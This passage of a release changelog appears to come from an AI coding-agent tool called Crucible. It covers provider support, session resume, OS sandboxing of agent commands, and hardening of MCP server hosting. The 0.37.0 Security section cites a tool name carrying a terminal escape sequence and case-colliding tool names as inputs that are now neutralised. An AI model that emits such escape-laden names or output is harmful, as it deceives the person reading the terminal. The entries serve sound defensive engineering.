- **Resume restores the full recorded conversation.** Earlier prompts, answers
  and tool output remain visible after compaction, with chronological compaction
  markers and newly persisted bounded diff previews. The large-session panel
  still controls model context independently of visible history.

- **Gemini continues after tool calls.** Tool results now include the original
  function name alongside the call ID, preventing Google's HTTP 400 rejection
  when Crucible sends a tool's output back to the model.

- **The model picker shows exact API IDs.** `/model` displays names such as
  `gpt-6-astra`, `gemini-3.8-flash` and `claude-fable-5-1` for every provider.
  Search still accepts friendly display names.

## [0.39.0] - 2026-09-07

### Added

- **Release and repository checks catch more failures before publication.**
  Installer tests cover platform discovery and downloads, while repository and
  dependency checks reject exposed credentials, cross-crate wildcard exports
  and unused direct dependencies. Terminal tests exercise idle quiescence and
  active-turn responsiveness, and scheduled canaries check live provider APIs.
  ([#592](https://github.com/augments-labs/crucible-code/pull/592))

- **Performance and portability regressions now have native Crucible evidence.**
  The performance suite measures argument-only startup exits, deterministic
  filesystem and process tools, active-turn input latency and CPU, synchronized
  streamed frames, and retained long-session memory. Rust CI also compiles each
  workspace package independently, while scheduled/manual canaries compare
  incremental builds, exercise live provider tool and usage records, verify the
  newest published installer lifecycle, and run baseline/candidate coding tasks
  without making external availability a pull-request verdict.
  ([#593](https://github.com/augments-labs/crucible-code/pull/593))

- **Gemini joins the model picker with API-key authentication.** Choose Gemini
  3.8 Flash, 3.7 Flash, 3.6 Flash or 3.1 Pro Preview using `GEMINI_API_KEY` or
  `/login google`; Google subscription logins are not offered. Gemini supports
  low, medium and high effort without changing the session's output ceiling.
  ([#594](https://github.com/augments-labs/crucible-code/pull/594))

- **Gemini can fetch pages through native URL context.** Requests use the
  session's API key and existing web permissions and return cited,
  model-extracted text. Google Search is unavailable in this release while its
  Search Suggestions display and grounded-result storage/reuse requirements
  are clarified; Gemini models and URL fetching remain available.
  ([#594](https://github.com/augments-labs/crucible-code/pull/594))

- **Claude Fable 5.1 and GPT-6 Astra preserve native reasoning across tool passes.**
  Both offer low through max effort, with vendor-specific handling when effort
  or context changes. New format 12 session logs retain bounded private
  continuation; existing formats 3–11 still resume, but older builds cannot
  resume the new format.
  ([#594](https://github.com/augments-labs/crucible-code/pull/594))

- **Configure and inspect the sandbox boundary.** `sandbox.filesystem`,
  `sandbox.network` and `sandbox.limits` control path access, domain grants,
  local sockets and command ceilings; native Windows rejects unreadable paths
  and network grants, while Linux/WSL2 and macOS enforce them. `/sandbox` shows
  the effective policy and platform prerequisites and lets you change persistent
  enablement while idle.
  ([#595](https://github.com/augments-labs/crucible-code/pull/595))

### Changed

- **Sandbox enablement is a boolean throughout the SDK.** Replaced the sandbox
  mode enum with `enabled`, removed degraded execution fallback, and aligned
  inspection, audit records and execution checkpoints with the configuration
  switch. Enabled policies cannot report an unconfined backend; obsolete
  checkpoint formats are rejected.
  ([#595](https://github.com/augments-labs/crucible-code/pull/595))

### Fixed

- **macOS and Windows downloads include the native sandbox helper.** Archives
  contain the matching broker beside Crucible, and Windows also offers the
  broker as a separate checksummed download. Installation instructions name
  the actual Windows setup and removal commands.

- **Stopping at the final stream read no longer commits private state or a recap.**
  Cancellation is checked again after EOF, before tool execution or replacement
  of the original session history.
  ([#594](https://github.com/augments-labs/crucible-code/pull/594))

- **Configured MCP working directories accept filesystem aliases.** Granted
  roots and working directories are compared in their canonical spelling, so
  a valid configured directory no longer fails sandbox preparation on platforms
  that resolve it through an alias.
  ([#595](https://github.com/augments-labs/crucible-code/pull/595))

## [0.38.0] - 2026-09-06

### Fixed

- **The prompt no longer draws `window unknown`.** Before a model has said how
  much of its window a session has used, the reading row keeps its place and
  says nothing; the bare status row ends at the session facts. The box that
  takes a key is its own screen and carries none of the prompt's chrome.

- **A command's answer is no longer clipped by the mark it hangs under.** An
  answer that reached the window's edge lost its last word once the corner
  mark was put in front of it; it now folds short of the mark, so the `/logout`
  answer about an environment key and the `/login` answer about a store that
  cannot be written are read whole.

- **Unsupported sandbox errors no longer recommend a removed setting.** The
  native-backend refusal no longer suggests the rejected `sandbox.mode` key.

- **Protected names remain protected across macOS filesystem aliases.** The
  Seatbelt policy matches repository and Crucible metadata names without case,
  so a case-only APFS directory rename cannot make their contents writable or
  move them outside the protected namespace.

- **Sandbox reports preserve fractional time limits.** Command and session
  ceilings retain their exact duration instead of rounding down to whole seconds.

- **A drag scrolls the transcript.** A drag resting at the top or foot of the
  transcript carries it a row at a time, and the wheel scrolls it while the
  button is held. The highlight stays on the words it began on, and a release
  copies what scrolled off the window along with what is still on it.

- **Long call, result and table lines wrap instead of ending in an ellipsis.**
  A tool call's arguments, the row its result hangs on, a command's answer and
  a table cell now wrap under their first row, indented to where their words
  began. `toolDetail` is the measure they wrap at rather than where they are cut.

- **Links, bullets and references are drawn the way a reader finds them.** A
  link is its underlined words carrying the address, without the address in
  brackets after them; a list bullet is heavier than the dot that parts two
  things on one row; `PR #435` and `issue #12` are one link, the word included.

- **Command answers hang off the line that asked.** A slash command's answer
  starts directly under the command with the corner mark in front of it, the
  opening card no longer draws an `authentication:` row, a successful `/login`
  says `login successful`, and a failed turn is drawn red without the mark.

- **Replay draws tool calls as they were drawn live.** A resumed session names
  calls to tools the model had looked up, such as web search and fetch, with
  their arguments rather than as bare names, and draws each call line as its
  result comes past rather than every line of a batch before any result.

- **Failed server startup keeps cleanup failures visible.** MCP handshake and
  catalogue failures stop the process explicitly; optional servers are skipped
  only when cleanup is confirmed. Missing-pipe failures in the MCP and RPC
  hosts preserve the original cause and stop error in `Unstarted::Unreaped`.

- **MCP servers are replaced only after confirmed cleanup.** An unconfirmed
  stop remains a disposal failure and prevents another preparation or restart.
  Failed partial preparation retains cleanup failures for the runner to report,
  while disposal still attempts every started server.

- **MCP sandbox audit records reach the session journal.** Preparation, restart
  and cleanup retain their run attribution, including lifecycle failures.
  Audit delivery happens before the next provider request and after disposal;
  a delivery error preserves the original operation and cleanup failures.

- **Failed sandbox startup keeps uncertain cleanup visible.** Startup errors
  stop and reap a spawned command within bounded waits. If cleanup cannot be
  confirmed, Crucible retains staging data, Linux projection evidence and the
  command slot instead of reporting successful cleanup or deleting the evidence.

- **Unavailable audit collectors no longer discard earlier records.** If one
  collector cannot be read, the registry retains every undelivered sandbox fact
  and returns an error.

- **Background commands remain reachable when cleanup fails.** Their rows and
  command slots stay held until cleanup succeeds, including when the original
  result was abandoned. A failed stop keeps the panel open with
  `Stop failed; x retries`; the next press retries the same command.

- **Failed local process cleanup remains visible.** Compatibility-mode stops
  retry unfinished cleanup, and a cached exit status cannot hide a prior
  supervisor failure. Unconfirmed cleanup retains staging data and its command
  slot instead of admitting more work on an unproved cleanup result.

- **Windows command cleanup confirms job membership.** After requesting
  termination, Crucible checks that the command's job has no active processes
  before reporting completion. Unavailable job state is an error, and an
  explicit stop bounds its wait for an empty job.


### Changed

- **`/login` asks for a key in a labelled box that takes a paste.** The first
  panel offers the ChatGPT and Kimi Code plans and *Provide your own API key*,
  which replaces *Console account*; the provider list names each provider with
  the variable it reads from, `set ANTHROPIC_API_KEY` and so on. The key box is
  framed and labelled with the provider, takes a pasted key whole, draws a dot
  per character, and saves on Enter only once something is held. A store that
  cannot be written is answered with `the key could not be saved` and the way
  back in for what stopped it — the permissions, another crucible holding the
  store, or a store that cannot be read and should be moved aside — never with
  a path. Leaving the box says `cancelled, nothing signed in`; a window too
  short to stand the box says so and asks for a taller one.

- **OS sandboxing is now opt-in through `sandbox.enabled` only.** Set it to
  `true` to require confinement; omitted settings default to off, and project
  settings cannot disable it. **Breaking:** `sandbox.mode` is rejected; replace
  `required` with `enabled: true` and `off` with `enabled: false`, and choose
  either explicit behavior if you previously used `degraded`.

### Added

- **Native Windows can now enforce the opt-in sandbox.** After the explicit
  Administrator setup, commands run as a dedicated low-privilege account under
  path-capability ACLs, persistent WFP network denial, a privilege-stripped
  write-restricted token, a private desktop, exact standard-handle inheritance,
  and a kill-on-close Job Object with an aggregate CPU ceiling. Native x86_64
  and ARM64 Windows CI provision the real backend and test workspace/protected
  writes, loopback denial, input forwarding, exit status, identity and
  descendant cleanup. Each command also receives a private `TEMP`/`TMP`
  directory. Windows retains the sandbox account's ordinary ACL access so the
  protected Win32 loader and developer tools can start; Crucible grants only
  declared roots, but ACLs that already grant the sandbox account or `Everyone`
  can remain writable. Explicit unreadable paths and patterns fail closed rather
  than claiming a read boundary Windows cannot apply with these stable APIs.

- **Windows sandbox setup is explicit, repairable, and account-scoped.** Run
  `crucible sandbox setup` once from an Administrator PowerShell to create a
  dedicated local identity, protect its random credential with machine-scope
  DPAPI, and install persistent outbound-deny WFP rules. Setup does not
  auto-elevate, can target another developer with `--owner`, and
  `crucible sandbox uninstall` disables the identity before removing it.

- **macOS can now enforce the opt-in sandbox with Seatbelt.** The native
  backend denies network access and writes outside declared roots, protects
  repository metadata, closes inherited descriptors, applies the open-file
  limit, and uses a private temporary directory. Intel and Apple silicon CI
  now require its native confinement tests to pass. The security guide records
  the trusted macOS code-validation metadata effect and the authority checks
  that remain mandatory before release.

- **Windows cleanup tests exercise failed observation and recovery.** Native
  job tests cover a refused state query after termination, a live job that
  reaches the stop deadline, and successful observation after that job ends.

- **Sandbox admission is tested before workspace materialization.** Concurrent
  preparations and cloned services share the requested command ceiling and the
  absolute sixteen-command limit, and dropping a session releases its slot.
  These regression tests run against compatibility and the enforcing backend;
  the enforcing CI job fails if its backend is missing.

- **A sandbox backend's capability claims are now checked against what it
  does.** `crucible_tools::conformance` is published for adapters outside this
  repository: it offers each backend the smallest policy that requires one
  feature and reads the claim and the answer together, so a backend that takes
  a policy it says it cannot hold, or refuses one it says it can, is a fault
  rather than a passing table. Answers are grouped into the families a backend
  is chosen by — isolation, materialization, network, resources, terminal,
  persistence, accounting and cost — and a feature no policy can name is
  reported as untested rather than kept.

- **`crucible --sandbox` prints the confinement a command here would run
  under.** Which backend enforces it and at what version, every feature that
  backend can and cannot hold, the reach and ceilings a command would get with
  each ceiling beside the claim it rests on, and whether anything was given up.
  The inspection record already held all of this; there was no way to read it
  without running something. Nothing is run to produce the report, and every
  path in it except your workspace root is a digest, so it can be pasted into an
  issue.

- **The sandbox now holds a process ceiling.** The broker is PID 1 of the
  namespace and caps the processes beneath it at 1024 whether or not a policy
  mentions one, the way it already zeroes the core-dump ceiling. A workload that
  forked in a loop was previously bounded by nothing the sandbox owned: the
  processor and descriptor ceilings do not help, because each new process gets
  its own. A policy may state fewer and the lower of the two applies.

  Stating a ceiling is a separate claim, and the Linux backend makes it only
  where the kernel counts processes per user namespace — 5.14 and newer. On an
  older kernel the count is the real user's across the whole machine, so
  `required` refuses a stated ceiling rather than applying a number that would
  bound the host's other work. The broker's own 1024 applies either way.

## [0.37.0] - 2026-09-04

### Changed

- **An interrupt now ends an MCP call at the press rather than at
  `requestSeconds`.** The reading side is a poll loop, so escape during a slow
  `mcp:<server>/<tool>` call comes back cancelled immediately instead of after
  the request patience. It still cannot reach the server: the request has gone
  and the tool may be running, so the interrupted server is finished with for
  the turn rather than asked a second question it would answer with the first
  one's reply.

- **`restarts` is now acted on.** A server whose process had already gone when
  crucible tried to write the call is started again, up to the number the
  record names, and the same call is sent once — the frame can be proven not to
  have left crucible, so nothing over there half-happened. Every other ending
  has a request outstanding and is refused whatever the ceiling says. A
  restarted server has to come back offering every tool this run published,
  each under the same name and the same schema, or it is stopped and the tool
  reported gone. The default of `0` is unchanged: one start and no more.

### Fixed

- **`RELEASING.md` and the performance gate now say the same thing.** The
  document called shared-runner numbers "a trend and nothing more" while
  `performance.yml` blocked every merge on exactly those numbers. All three
  runs of the probes are now described for what each one decides, and what to
  do when the shared runner reds and a quiet machine holds is written down —
  which is to change the budget deliberately, not to re-run until green.

- **The crate-graph check now reads the manifests it was written for.** It
  looked for a dependency key spelled out to an `=`, and every member writes
  `crucible-core.workspace = true`, so it matched nothing in any crate and
  compared the empty set against the allowed layering. It also read
  `[workspace.dependencies]` as edges of the root package, which would have
  given the root every edge in the workspace. Both are corrected, and the
  layering it was always meant to enforce is enforced.

### Security

Everything below is crucible reading what somebody else's program said. None of
it is a report from the field; it is the result of auditing the boundary the
`mcp` block opened.

- **Nothing a tool, a server or a model writes can steer the terminal any
  more.** Escape sequences are taken out of every span at the one place spans
  are built, so a tool named `bash\e[2A`, a directory a server printed, and a
  block of output that clears the screen are shown as words rather than obeyed.
  A control character becomes a space, which keeps the row's measured width
  honest.

- **Two tool names that differ only in case are refused.** A permission rule
  matches a name without case, so a verdict given for `search` would be spent
  on `Search`. The catalogue refuses the pair where it reads it, and the tool
  snapshot refuses it again for any other source of tools.

- **A restarted server is checked against everything it published, not the tool
  in hand.** The model can see the whole catalogue that went out at start-up
  and may call any of it next, so a server that comes back having reshaped a
  tool nobody has called yet is stopped just the same.

- **An exchange now has a ceiling over the whole of it.** `requestSeconds` was
  spent on a single quiet stretch and handed back whenever anything moved, so a
  server that said one byte just short of it and then went quiet again was
  never silent long enough to be given up on. The handshake and the catalogue
  read also end at an interrupt now, as a call already did.

- **A write that ran out of patience is no longer counted as never sent.** Those
  bytes are with the thread that owns the pipe and may yet be read; treating
  that as unasked would let a restart repeat a call the server had already
  taken. Only the endings that can be proven not to have reached the far end
  count as unsent.

- **Answers crucible cannot read are read as failures.** A result whose
  `isError` is written in something other than a boolean is reported failed,
  because a working result called a failure costs a call and a failure called a
  result is the model told a thing happened that did not.

- **Two more retained spellings are bounded.** A `nextCursor` is opaque to
  crucible and handed straight back, which is exactly why nothing about it
  would have noticed it growing; an unreadable JSON-RPC `id` was quoted into a
  message whole, and a frame is a megabyte.

- **A backend's lost connection is no longer reported as a key nobody
  pressed.** The sandbox reader keeps `ConnectionAborted` for its own giving-up,
  so a backend raising it was crucible telling the turn the user had
  interrupted.

- **A confined command now runs under a processor and descriptor ceiling.** The
  standard policy stated no quota at all, so a command the sandbox let run was
  bounded by what it could reach and not by what it could spend: a loop that
  never returns held a core until somebody noticed, and a descriptor leak ran
  to the machine's own limit. An hour of processor time per process and 4096
  open files — generous enough that nothing which worked before stops working,
  and far below where a runaway reaches the rest of the machine. A command may
  narrow those; it can no longer drop them, which is what starting from
  `SandboxResourceLimits::default()` silently did. Memory, process count and
  disk are deliberately still unstated, with the reason recorded next to the
  ceilings that are: a limit no backend applies bounds nothing and reads as a
  settled question.

- **`deny.toml` now refuses duplicate and unwanted crates.** Two copies of one
  crate are two copies of one bug, and nothing said which one a vulnerable call
  went through. `multiple-versions` and `wildcards` are denied, the five
  duplicates this tree cannot collapse are skipped by exact version with the
  graph that pins each one written down, and OpenSSL is refused outright so a
  second TLS trust store cannot arrive underneath rustls. `dependency-policy.yml`
  runs `cargo deny check bans` alongside licences and sources, under
  `CI required`.

## [0.36.0] - 2026-09-03

### Added

- **`mcp.servers` says which MCP servers exist on this machine.** Each record
  names the program, its arguments, its directory, its environment and its
  timing, keyed by the name its tools will be qualified by — `docs` makes the
  server's `search` tool `mcp:docs/search`. The block is read and checked,
  refusing a name holding `:` or `/`, a `command` that is neither absolute nor
  a bare name, and any record written in a file that arrived with a checkout.
  Secrets go in `envFrom`, which holds variable names on both sides rather than
  values.

- **`--with-mcp <NAME>` hosts one of those servers for the run.** Repeat it for
  each server you want; a run that names none starts none. A hosted server is
  started confined the way a command run through `bash` is, given exactly the
  variables its record names and nothing of crucible's own, asked once what it
  offers, and stopped when the turn ends. Its tools are called as
  `mcp:<server>/<tool>`, so nothing a server offers can take over a name
  crucible already uses. A name nothing wrote down stops the run rather than
  being left out quietly. An interrupt refuses a call that has not been sent
  yet; one already on its way ends with the server's answer or with
  `requestSeconds`. `restarts` is still read and not acted on.

### Changed

- **Allowing an extension now records which extension you allowed.**
  `extensions.<id>.enabled` no longer permits anything on its own: a
  `digest` key beside it holds the manifest digest `crucible --extensions`
  prints, and an extension runs only when the two agree. An extension that
  updates itself, or that something else overwrote, keeps its identifier and
  loses its digest, so a decision you made about one program cannot be
  inherited by another. The listing's `enabled` line is now `may run`, and
  says which half of the decision is missing.

## [0.35.0] - 2026-09-03

### Added

- **Approved commands now run behind operating-system confinement on Linux.**
  Crucible starts `bash` in a verified Bubblewrap boundary that exposes only
  the selected workspace and minimum read-only runtime, denies network access,
  closes undeclared descriptors, protects repository and Crucible metadata,
  limits time/output/concurrency, and kills the complete sandbox process tree.
  If that boundary cannot be prepared, the command fails before it starts.
  Bubblewrap 0.11.0 or newer is required; an older one is reported as an
  unavailable backend, and a launch it refuses quotes its message.

- **Linux release archives ship the sandbox broker.** `crucible-sandbox-broker`
  is PID 1 of every confined command, and the installer now places it beside
  `crucible`, restores both together if an upgrade fails, and points out a
  directory owned by another user or writable by group or others, which would
  make Crucible refuse to trust it. `uninstall.sh` removes it with the
  executable.

- **Sandbox policy is now a reusable, inspectable host contract.** Backends
  negotiate exact capabilities before effects; bounded manifests,
  requested/effective policy identities, credential projections, command
  guardrails, usage, cleanup and ancestry-aware lifecycle facts give later MCP
  and extension processes the same boundary without changing tool arguments.

- **Writable roots are published transactionally on Linux.** A confined
  command writes into a private projection of each writable root. An ordinary
  exit, zero or nonzero, publishes the changed paths through a checksummed
  write-ahead log; a signal, deadline, interrupt or output violation discards
  them; a root changed outside the sandbox is left untouched. Publication is
  serialized across commands, an abandoned transaction is recovered or
  quarantined at the next preparation, and a detached command's start result is
  accepted only once it is durably stored.

- **`crucible --extensions` lists what is installed in
  `~/.crucible/extensions` and stops.** Each directory's `manifest.json` is
  read for what the extension calls itself, what it asks to be allowed to do
  and the digest crucible takes over the file's own bytes; nothing installed is
  run to produce the list. A manifest that will not parse is listed with its
  reason rather than hiding the ones that will. Crucible does not yet run
  extensions.
- **`extensions.<id>.enabled` records which installed extensions you allow.**
  Installed is not permitted: an extension is off until you turn it on, and the
  listing says which of the two each one is. The key is read only from the
  configuration file in your home directory — a project file carrying it is
  refused, because a committed file turning on code on your machine is a
  decision only you can make.
- **The listing says whether this crucible could host each extension.** A
  `hosted` line answers before the question of whether you allowed it, because
  allowing one written against another protocol, or for a crucible later than
  the one you are running, would change nothing. An extension asking for more
  of the protocol than this build has is hosted anyway, on the part they both
  know, and the listing says which part that is.
- **`extensions.<id>.config` holds an extension's own settings.** Whatever
  names its documentation gives, in any JSON they take; crucible checks that
  the block is a block and reads nothing inside, because refusing a key it has
  never heard of would mean deleting a line the extension told you to write.
  The listing names what you wrote and never what you set it to, and the key is
  read only from your home file — crucible cannot weigh the danger of a name it
  cannot read, so a committed file may not write one on your behalf.

### Changed

- **`sandbox.mode` defaults to `required`.** A home configuration may
  deliberately select documented `degraded` or `off` compatibility behavior;
  workspace configuration and descendants cannot weaken the user's effective
  requirement, and compatibility execution is always reported as unconfined.
  There is no enforcing backend on macOS, Windows or FreeBSD, so a `bash`
  command there fails before it starts until a home configuration selects
  `degraded` or `off`.

## [0.33.0] - 2026-09-01

### Added

- **A run of calls that only looked around is one line.** Reading files,
  searching for patterns, listing directories and running commands that only
  report now count into a single row — `Searched for 1 pattern, read 4 files` —
  which lights up under the pointer and opens every result in the run at once.
  A single lookup keeps the row it always had. A line settles into the
  transcript each time the agent goes back to the model, so a turn that spends
  minutes looking around fills the screen as it goes.

- **Bare issue and pull-request numbers are links.** `#487` in an answer points
  at the repository the checkout was cloned from, read out of the `origin`
  remote; a checkout with no recognised remote draws the number as before.

### Fixed

- **The result corner no longer appears where there is no result.** Compaction
  reports itself between rules, as it is documented to, rather than hanging
  under a `└` that belongs to a tool result or a slash command's output.

- **Calls waiting above the box are counted, not one of them named.** A
  response that asks for eight fetches at once says `8 WebFetch` over the
  working row, falling as each answers and joins the transcript, rather than
  holding the first of the eight there until it came back. A command is still
  named, since `ctrl+b` points at a row.

- **A lone call with nothing live about it is written where it is asked for.**
  `WebSearch` and `WebFetch` print nothing and cannot be backgrounded, so their
  row goes into the transcript when the call goes out rather than waiting for
  the network. Calls that stream output, that `ctrl+b` can leave running, or
  that share a pass with others still commit when their tool answers, which is
  what keeps each result under the call it answers.

- **A sent attachment shows its label, not its path.** The transcript row reads
  `[Image #1]`.

- **A record-shaped tool result is summarised as a record.** `gh pr view --json`
  and anything else opening like one is squeezed onto its row in the order it
  arrived, rather than showing whichever key sorted first.

- **A backgrounded command that ends says which command it was in your words.**
  The row uses the call's own one-line description where it has one, so a
  command whose turn has scrolled away is still recognisable.

## [0.32.0] - 2026-08-31

### Added

- **Framework history is now separate from the provider transcript.** Session
  logs retain versioned ancestry, prompt-cache attempt facts, tool-invocation
  recovery states and namespaced custom entries without widening the closed
  message vocabulary or sending custom state to a model by default.

- **Interrupted execution has a bounded durable contract.** Owner-only atomic
  checkpoints can retain approvals, external tool results and human input with
  stable action and invocation identities; resume revalidates authority and
  cache semantics, while ambiguous side effects retry only when their effect
  class and idempotency evidence make that safe.

### Changed

- **New session logs use format 11.** Format 11 adds versioned `run_item`
  journal lines outside conversation replay. Format 10 and every earlier
  compatible format remain readable.

### Fixed

- **Cancelling compaction before its provider stream exists is a clean stop.**
  Escape now leaves the conversation unchanged whether cancellation lands just
  before streaming or while recap text is arriving.

## [0.31.0] - 2026-08-31

### Added

- **Prompt caching is enabled by default through each shipped provider's native
  mechanism.** OpenAI and Kimi receive opaque session-scoped routing keys,
  Anthropic receives its short-lived automatic cache control, and `/cache`
  reports the resolved policy, exact capability, wire attempt, provider usage,
  cost provenance and redacted persistent-resource state.

- **Prompt-cache policy, accounting and optional persistent resources now have
  provider-neutral contracts.** Configuration can narrow mechanism, retention,
  isolation and resource authority; usage and pricing preserve unknown values;
  and explicitly authorized remote resources use bounded, private metadata with
  deadline-aware reconciliation and cleanup.

## [0.30.0] - 2026-08-31

### Added

- **Each model pass now receives a typed, bounded context assembled from current
  runtime facts.** Stable instructions, tool and skill rosters, configuration,
  permissions and session facts are sent once and then only when they change;
  compaction and resumed sessions preserve or safely rebuild that context.

## [0.29.0] - 2026-08-31

### Added

- **Tool calls now run through one bounded, generation-aware platform.** Tool
  descriptors and their provenance are owned and checked, live rosters refresh
  between passes without invalidating admitted calls, and opt-in parallel or
  resource-exclusive tools remain bounded and return results in model-call
  order. The built-in roster stays sequential with the same names, schemas and
  ordering.

### Changed

- **Long command output is bounded while its pipes are read.** Crucible keeps a
  fixed beginning and rolling end, tells the model the original size and the
  omitted middle, and applies the 30,000-byte result ceiling after JSON-string
  escaping so quotes and control characters cannot cross it.

- **Repository Codex sessions start with memories disabled.** The checked-in
  `.codex/config.toml` now makes the project default explicit.

### Fixed

- **Long `ask_user` answer descriptions wrap instead of stopping at the right
  edge.** Supporting text beneath an answer now continues on aligned rows, and
  the panel gives up decorative spacing before it gives up those words.

## [0.28.2] - 2026-08-30

Nothing here changes how crucible behaves; there is no reason to upgrade for
it. The release carries one test fix. The case covering the theme picker
opening mid-turn waited on a phrase that its own fixture repeats forty times,
so the wait ended on the first of them and what the case captured was decided
by how much of the answer had arrived by then.

## [0.28.1] - 2026-08-30

### Fixed

- **Text in an `ask_user` specimen stays inside its box.** Terminal control
  characters were removed before drawing but not before sizing the box, so a
  specimen row could cross the edge calculated for it. The box now measures the
  same safe text that reaches the terminal.

## [0.28.0] - 2026-08-29

### Added

- **What the model is asked under is now yours to set.** A `systemPrompt` block
  chooses the `tone` an answer comes back in — `concise` for the result,
  `explanatory` for why it is that one, `learning` for what to know before
  touching the code again — while `append` adds a paragraph of your own to
  crucible's instructions every turn. `custom` replaces those instructions
  outright and is read only from your home file, because a repository may not
  take that guard away from whoever cloned it. See
  [Configuration](docs/configuration/configuration.md#systemprompt).

### Changed

- **crucible's standing instructions were rewritten.** The prompt every turn
  carries now says what a settings layer or a project file settles before
  crucible reads anything, how to hold one task across a whole session, and how
  to report where the work actually stands. It also names the tools this run
  registered, off the registry that holds them, so a build that stops offering
  one cannot go on advertising it in a sentence nobody edited.

- **A command that ends between turns is remembered like one that ends
  mid-turn.** Its ending used to reach the next turn through the prompt, which
  is written again every turn, so the model was told once and had forgotten by
  the turn after. It now goes where the same ending goes when it lands
  mid-turn — into the transcript — so one fact has one lifetime whichever moment
  it arrives in.

## [0.27.1] - 2026-08-28

### Changed

- **<kbd>Ctrl</kbd>+<kbd>B</kbd> tells the agent you were the one who let go.**
  A command the agent asked to run in the background and a command you pressed
  the key on came back with the same sentence, so an agent that had asked to
  wait was left to guess why it was not waiting any more — and would sometimes
  start the command again. The result now says the developer stepped in and to
  carry on with whatever does not depend on it.

- **A command that ends mid-turn reaches the agent mid-turn.** Its ending was
  written on the screen the moment it happened but held for the agent until the
  next turn started, so a long turn could finish an entire plan around a server
  that had already fallen over. It now arrives between one step and the next, in
  the same words, and is still told exactly once — whichever gets there first
  says it.

## [0.27.0] - 2026-08-28

### Changed

- **Session logs are written at format 9.** A tool result now records how many
  lines the call added and removed, so a resumed session can draw the change
  header the live screen drew. Logs from format 8 and earlier still replay, and a
  session started before this release keeps the format its header was written at.
  A log started now says format 9, which an older build refuses rather than
  half-understands.

### Fixed

- **A resumed session says again what a long conversation cleared.** Making room
  replaces the oldest tool results with a placeholder, because the model stops
  being sent them — but the reader watched those results come back, so a session
  picked up again showed a placeholder where they remembered an answer. The
  words are put back on the row now, beside the transcript rather than in it:
  nothing that builds a request can reach them.

- **A resumed session says again what a call changed.** A file-changing call
  came back on the screen as the tool's own sentence about it, so a session
  picked up again read as though nothing had moved. The counts header is drawn
  from the log now, in the transcript and in the picker preview. The lines
  themselves stay live-only — they are never written down — and with them the
  note saying how many the block left out.

- **Markdown answers no longer gain blank rows as they stream.** A bullet list
  or fenced block arriving in pieces drew a blank row inside itself, because the
  row separator between blocks was asked for while the block was still open —
  whether the piece stopped mid-row or exactly at a line break. The same answer
  now draws the same rows however the wire was cut.

## [0.26.0] - 2026-08-28

### Added

- **MP4 videos can be attached to Moonshot models that accept video.** Named
  `.mp4` files are checked as ISO base-media containers before being sent with
  Moonshot's native video request shape.

### Changed

- **Transcript result rows now read as subordinate output.** Slash-command
  answers, tool results, attachments, and API failures use `⎿`; structural marks
  stay out of copied text while a literal `⎿` remains selectable. Attachments are
  labelled by kind and sequence, such as `[Image #1]` and `[Video #1]`.

### Fixed

- **Repeated Ctrl+V image pastes keep working, including during a turn.** The
  desktop clipboard connection is reused, session changes refresh the attachment
  destination, and attachment count is not artificially limited.

## [0.25.2] - 2026-08-27

### Fixed

- **Renaming a session with a long title now types where you can see it.** A
  title is usually the first thing that was asked — a sentence, in a pane half
  a window wide — and the field was cut at the pane's edge, so every keystroke
  after that redrew the same picture and the cursor sat in the pane beside it.
  The field follows its cursor now, and so does the search line above it,
  here and in `/model`.

- **The picker says when a rename is open.** The row being typed on takes the
  accent a field takes, and the keys row under the panes says
  `enter to save · esc to cancel` — the preview stops offering to resume,
  because <kbd>Enter</kbd> is the rename's while one is open.

## [0.25.1] - 2026-08-27

### Fixed

- **Wheeling back through a preview no longer empties it.** The window over a
  marked session's tail could shrink to a single row, so scrolling back blanked
  the pane instead of walking it; it now stops where the pane is full.

- **The picker keeps the row saying which keys it answers to.** A panel standing
  over the box was laid out into the whole window while the row under the box
  stayed the session's, so its last row fell off the bottom.

- **`/resume` says what it was designed to say.** The search hint, the heading,
  the line under the preview, the empty states and the keys row are the agreed
  wording, an empty rename is refused where it was typed, and a session the
  index holds no message count for no longer claims to hold none.

## [0.25.0] - 2026-08-27

### Added

- **`/resume` stands this directory's sessions beside a preview of the one you
  are on.** Type to narrow the list by title or branch, walk it with the arrows,
  and the pane beside it draws the end of the marked session the way the live
  transcript draws it, so what <kbd>Enter</kbd> puts back is what you were just
  reading. <kbd>Ctrl+R</kbd> renames a session and the name is kept for later
  runs, <kbd>Esc</kbd> steps out of a rename, then a query, then the screen, and
  a run with no keyboard still gets the numbered listing.

- **`--resume <id>` picks up the exact session the id names.** crucible prints
  that command as it ends, so the way back to a session survives newer sessions
  started in the same directory. An id this workspace has no record of is
  refused by name, and `--resume` and `--continue` cannot be asked for together.
  Session files are now named by UUID v7 — still newest first — and sessions
  recorded by earlier releases keep their names and stay continuable.

## [0.24.1] - 2026-08-26

### Fixed

- **Only a command that can be left running offers <kbd>Ctrl+B</kbd>.** Native
  web search, fetch and other synchronous tools no longer display a background
  action they cannot perform; Bash calls keep the hint and keybinding, with the
  capability carried explicitly from the tool through the runner.

## [0.24.0] - 2026-08-26

### Added

- **The arrow keys walk back through prompts you have already sent.** On an
  empty line <kbd>↑</kbd> and <kbd>↓</kbd> reach the last hundred prompts typed
  in this directory, kept between sessions, and the top border of the box counts
  the walk as `history 1/100`. Editing the line ends the walk and takes the count
  with it, and a wrapped line or an open command list keeps the keys it had.

## [0.23.5] - 2026-08-26

### Fixed

- **Native web search and fetch work with ChatGPT accounts again.** OpenAI side requests now use the streaming Responses shape the account endpoint requires, read both public-API and account-style completion events, and reject truncated or model-only answers instead of reporting them as empty results. Hosted web operations are required; Anthropic operations are bounded to one use, and Kimi search now sends the official bounded request fields and rejects malformed success bodies.

- **Live context status no longer appears to regain room without compaction.** Fresh provider counts still decide accounting and safety, while the visible percentage keeps the fullest state already shown during an active uncompacted run instead of reading `0%`, rising, and falling again as exact usage corrects local estimates. The compaction bar now takes exactly two thirds of its former responsive width, and a completed recap remains visibly at `100%` for half a second without delaying the worker.

### Internal

- **Agent guidance and CI now have one owner per concern.** One unavoidable clean-room rule remains always loaded; architecture, dependency, writing and gate procedures are on-demand skills, while compiler tests and deterministic repository checks enforce observable policy. Blocking CI now aggregates focused Rust, repository, dependency and performance workflows, verifies successful jobs leave a clean worktree, compiles every feature and public documentation link, and no longer measures pull requests by changed-line count; shared Cargo metadata and dependencies are inherited from the workspace root, and the root README is a user-facing front door rather than a second manual.

## [0.23.4] - 2026-08-26

### Changed

**Long context is now an explicit choice.** Without configuration, Crucible
uses a 200k context window for Anthropic, 272k for OpenAI and 256k for Moonshot,
even where a model accepts more. The existing reserve is applied separately;
